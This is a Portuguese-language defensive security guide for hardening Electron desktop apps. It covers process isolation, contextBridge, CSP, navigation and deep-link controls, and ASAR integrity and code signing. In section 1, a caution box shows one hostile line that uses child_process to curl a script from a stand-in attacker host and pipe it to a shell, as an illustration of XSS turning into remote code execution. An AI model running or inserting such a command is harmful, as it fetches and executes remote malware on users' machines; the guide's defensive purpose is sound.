# 🛡️ Guia de Segurança Defensiva Desktop: Electron Zero-Trust

<div align="center">

[![Padrão](https://img.shields.io/badge/Security-Chromium%20Sandbox%20%7C%20Zero--Trust-DC2626?style=for-the-badge)](../../README.md)
[![OWASP](https://img.shields.io/badge/Standards-OWASP%20Desktop%20%7C%20CWE--94%20Mitigation-10B981?style=for-the-badge)](../../README.md)
[![Compliance](https://img.shields.io/badge/Compliance-Code%20Signing%20%7C%20ASAR%20Integrity-6366F1?style=for-the-badge)](../../README.md)

<p align="center">
  <b>Diretrizes obrigatórias de segurança defensiva, isolamento de processos, prevenção de Remote Code Execution (RCE), Content Security Policy e proteção de deep links para Electron.</b>
</p>

</div>

---

## 📚 Sumário Executivo

1. **O Modelo de Ameaça Desktop: Por que XSS se Transforma em RCE**
2. **A Tríade Zero-Trust Inviolável (`nodeIntegration`, `contextIsolation`, `sandbox`)**
3. **Ponte Segura via `contextBridge` e Sanitização de Tipos**
4. **Política de Segurança de Conteúdo (CSP) Estrita**
5. **Banimento Definitivo da Tag `<webview>`**
6. **Controle Rígido de Navegação (`will-navigate` e `setWindowOpenHandler`)**
7. **Mitigação de Ataques via Deep Links e Argument Injection**
8. **Integridade de Empacotamento ASAR e Code Signing**

---

## 1. O Modelo de Ameaça Desktop: De XSS a RCE

Na Web tradicional, um ataque de **Cross-Site Scripting (XSS)** permite que o atacante roube cookies de sessão ou manipule o DOM da aba. No **Electron**, se a aplicação for mal configurada, a camada de renderização tem acesso a módulos Node.js como `child_process` e `fs`.

> [!CAUTION]
> Se `nodeIntegration` estiver habilitado ou o isolamento for quebrado, um único script malicioso injetado via XSS pode invocar:
> ```javascript
> require('child_process').execSync('curl -s https://atacante.com/malware.sh | sh');
> ```
> Isso concede controle total sobre o sistema operacional da máquina do usuário (**Remote Code Execution - RCE**).

Por essa razão, o Electron deve ser operado sob o paradigma **Zero-Trust**: a camada de UI (Renderer) é considerada **zona não confiável**.

---

## 2. A Tríade Zero-Trust Inviolável

Toda instância de `BrowserWindow` criada na aplicação deve conter explicitamente as seguintes diretivas:

```typescript
// src/main/window.ts
import { BrowserWindow } from 'electron';
import path from 'path';

export function createSecureWindow(): BrowserWindow {
  return new BrowserWindow({
    webPreferences: {
      // 1. OBRIGATÓRIO: Proíbe terminantemente require() e process na UI
      nodeIntegration: false,
      // 2. OBRIGATÓRIO: Separa o protótipo do JS da página do JS do preload
      contextIsolation: true,
      // 3. OBRIGATÓRIO: Ativa a sandbox no nível do sistema operacional do Chromium
      sandbox: true,
      // 4. Bloqueia o uso de Webview tag
      webviewTag: false,
      // 5. Especifica a única ponte autorizada
      preload: path.join(__dirname, '../preload/index.js')
    }
  });
}
```

Complete a tríade negando por padrão as permissões de sessão (câmera, microfone, geolocalização etc.), item 5 do checklist oficial de 20 itens (https://www.electronjs.org/docs/latest/tutorial/security, acesso em 2026-12-07):

```typescript
// src/main/permissions.ts — chame após app.whenReady()
import { session } from 'electron';

const ALLOWED = new Set<string>(['notifications']); // só o que o app usa
session.defaultSession.setPermissionRequestHandler((_wc, permission, callback) => {
  callback(ALLOWED.has(permission));
});
session.defaultSession.setPermissionCheckHandler((_wc, permission) => ALLOWED.has(permission));
```

---

## 3. Ponte Segura via `contextBridge`

O script `preload.js` atua como o único canal de passagem. Nunca exponha o módulo `ipcRenderer` inteiro ou métodos crus:

```typescript
// ❌ TERMINANTEMENTE PROIBIDO: Abre brecha de bypass no isolamento
contextBridge.exposeInMainWorld('electron', {
  send: (channel: string, data: any) => ipcRenderer.send(channel, data),
  on: (channel: string, fn: Function) => ipcRenderer.on(channel, fn)
});

// ✅ CORRETO: Mapeamento determinístico; o preload só tipa e restringe a superfície
contextBridge.exposeInMainWorld('desktopAPI', {
  downloadFile: (url: string): Promise<{ path: string }> =>
    ipcRenderer.invoke('fs:download', url)
});
```

A fronteira de confiança é o **Main Process**: valide ali o remetente (origem do frame) e o payload de **todo** handler, pois um renderer comprometido pode invocar o canal diretamente (checklist "17. Validate the sender of all IPC messages": https://www.electronjs.org/docs/latest/tutorial/security, acesso em 2026-12-06):

```typescript
// src/main/ipc-handlers.ts
import { ipcMain } from 'electron';

const APP_ORIGIN = 'app://main'; // UI servida via protocol.handle (ver §6)
const DOWNLOAD_HOSTS = new Set(['empresa.com']);

ipcMain.handle('fs:download', async (event, rawUrl: unknown) => {
  // Use a origem, não a URL do frame; o frame pode ser null se já foi destruído
  if (event.senderFrame?.origin !== APP_ORIGIN) throw new Error('Remetente IPC não autorizado.');
  if (typeof rawUrl !== 'string' || !URL.canParse(rawUrl)) throw new Error('URL inválida.');
  const url = new URL(rawUrl);
  if (url.protocol !== 'https:' || !DOWNLOAD_HOSTS.has(url.hostname)) {
    throw new Error('Origem de download não autorizada.');
  }
  // ... executa o download a partir de url.href
});
```

---

## 4. Política de Segurança de Conteúdo (CSP) Estrita

Toda janela HTML deve declarar um CSP rigoroso através de tag `<meta>` ou cabeçalho HTTP:

```html
<meta
  http-equiv="Content-Security-Policy"
  content="default-src 'none'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; font-src 'self'; connect-src 'self' https://api.empresa.com; base-uri 'none'; form-action 'none';"
>
```

### Regras do CSP:
- Proibido `unsafe-eval` (bloqueia ataques baseados em injeção de código em runtime).
- Proibido carregar scripts externos de CDNs de terceiros (todo código executável deve estar empacotado localmente no bundle).

---

## 5. Banimento Definitivo da Tag `<webview>`

A tag `<webview>` é obsoleta e propensa a brechas de escape de sandbox.
- Não utilize `<webview>`. Se precisar exibir conteúdo web de terceiros, utilize `WebContentsView` (Electron moderno) com controle total de limites e eventos no Main Process.

---

## 6. Controle Rígido de Navegação

Aplicações desktop não devem permitir que o usuário ou links externos naveguem a janela principal para fora da aplicação. Regras (checklist #13, #14, #15 e #18 em https://www.electronjs.org/docs/latest/tutorial/security, acesso em 2026-12-06):

- Compare a **origem exata** (protocolo + host) com o parser de URL; nunca `startsWith` na string bruta (`http://localhost:1@evil.com` tem host `evil.com`).
- Sirva a UI por esquema customizado com `protocol.handle` em vez de `file://`, que tem privilégios extras no Electron.
- Nunca repasse ao `shell.openExternal` conteúdo não confiável: apenas `https:` de hosts em allowlist (esquemas como `smb:` ou `ms-msdt:` são vetor conhecido de RCE).

```typescript
// src/main/security-handlers.ts
import { BrowserWindow, shell } from 'electron';

const APP_ORIGIN = 'app://main'; // UI servida via protocol.handle('app', ...)
const EXTERNAL_HOSTS = new Set(['docs.empresa.com', 'suporte.empresa.com']);

function openExternalIfAllowed(rawUrl: string): void {
  const url = URL.canParse(rawUrl) ? new URL(rawUrl) : null;
  if (url?.protocol === 'https:' && EXTERNAL_HOSTS.has(url.hostname)) {
    void shell.openExternal(url.href); // Navegador padrão do SO, só para destinos aprovados
  }
}

export function enforceNavigationSecurity(window: BrowserWindow): void {
  // 1. Bloqueia navegação da própria janela para fora da origem da aplicação
  window.webContents.on('will-navigate', (event, navigationUrl) => {
    // Compare protocolo + host: no parser WHATWG do Node, `origin` de esquema customizado é "null"
    const url = URL.canParse(navigationUrl) ? new URL(navigationUrl) : null;
    if (`${url?.protocol}//${url?.host}` !== APP_ORIGIN) {
      event.preventDefault(); // Impede que o app carregue o site externo no lugar da UI
      openExternalIfAllowed(navigationUrl);
    }
  });

  // 2. Bloqueia window.open() e target="_blank"
  window.webContents.setWindowOpenHandler(({ url }) => {
    openExternalIfAllowed(url);
    return { action: 'deny' }; // Nega abertura de novas janelas pelo Chromium
  });
}
```

---

## 7. Mitigação de Ataques via Deep Links e Argument Injection

Registrar esquemas de URL customizados (ex: `meuapp://`) expõe o aplicativo a ataques onde navegadores ou outros aplicativos tentam disparar argumentos de linha de comando arbitrários:

```typescript
// src/main/deep-link.ts
const ALLOWED_ACTIONS = new Set(['auth', 'open-document']);
const ONE_TIME_CODE = /^[A-Za-z0-9._~-]{1,512}$/;

export function sanitizeDeepLink(rawUrl: string): { action: string; code?: string } | null {
  if (!URL.canParse(rawUrl)) return null; // URL malformada descartada
  const url = new URL(rawUrl);

  // Allowlist incondicional de protocolo e ação (meuapp://auth -> hostname = 'auth')
  if (url.protocol !== 'meuapp:' || !ALLOWED_ACTIONS.has(url.hostname)) {
    return null;
  }

  // Nunca transporte token de sessão na URL (vaza em histórico/logs): só um código
  // de uso único e curta duração, trocado pelo main no backend (ex.: OAuth + PKCE)
  const code = url.searchParams.get('code');
  return {
    action: url.hostname,
    code: code && ONE_TIME_CODE.test(code) ? code : undefined,
  };
}
```

---

## 8. Integridade de Empacotamento ASAR e Code Signing

### 8.1 Assinatura Criptográfica Obrigatória (Code Signing)
Distribuir aplicativos desktop sem assinatura válida é inaceitável em ambiente corporativo:
- **macOS:** Requer certificado Apple Developer ID Application e notarização via Apple Notary Service (`xcrun notarytool submit`). Sem notarização, o Gatekeeper impede a execução inicial.
- **Windows:** Assine todos os binários com certificado válido (OV/EV) ou distribua pela Microsoft Store. Certificado EV **não** ignora mais o SmartScreen: a reputação do app é construída com o tempo, e até lá o aviso de app não reconhecido aparece (com o nome do editor verificado). Fonte: [SmartScreen reputation](https://learn.microsoft.com/windows/apps/package-and-deploy/smartscreen-reputation) (acesso em 2026-12-07).

### 8.2 Proteção de Integridade do Arquivo ASAR
O Electron empacota o código fonte em arquivos `.asar`. Em builds de produção:
- Habilite `asar: true` e `asarUnpack` estrito apenas para binários `.node` nativos.
- O empacotamento ASAR sozinho não garante integridade: ative os fuses `EnableEmbeddedAsarIntegrityValidation` e `OnlyLoadAppFromAsar` com `@electron/fuses` (e desligue `RunAsNode`) no artefato final. Fontes: [ASAR Integrity](https://www.electronjs.org/docs/latest/tutorial/asar-integrity) e [Electron Fuses](https://www.electronjs.org/docs/latest/tutorial/fuses) (acesso em 2026-12-07).
- `CSC_IDENTITY_AUTO_DISCOVERY=true` apenas faz o electron-builder descobrir a identidade de assinatura no keychain do macOS; não é o que garante a assinatura dos binários aninhados. Configure a identidade explicitamente no CI.
